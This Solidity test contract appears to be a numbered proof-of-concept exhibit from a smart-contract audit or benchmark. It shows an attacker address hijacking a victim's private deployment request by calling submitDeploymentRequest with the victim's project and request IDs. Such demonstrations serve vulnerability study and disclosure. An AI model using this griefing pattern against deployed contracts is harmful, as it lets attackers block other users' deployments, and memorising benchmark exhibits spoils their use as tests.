// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address honestWorker = address(0x1234);
        address attacker = address(0xA77AC);

        bytes32 pid = keccak256("private-grief-project");
        string memory proposal = "base64proposal";
        string memory url = "https://example.com";

        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, proposal, honestWorker, url
        );

        vm.prank(attacker);
        bool ok;
        try blueprint.submitDeploymentRequest(pid, requestID) returns (bool accepted) {
            ok = accepted;
        } catch {
            ok = false;
        }

        assertTrue(ok, "attacker could not lock private deployment request");
    }
}
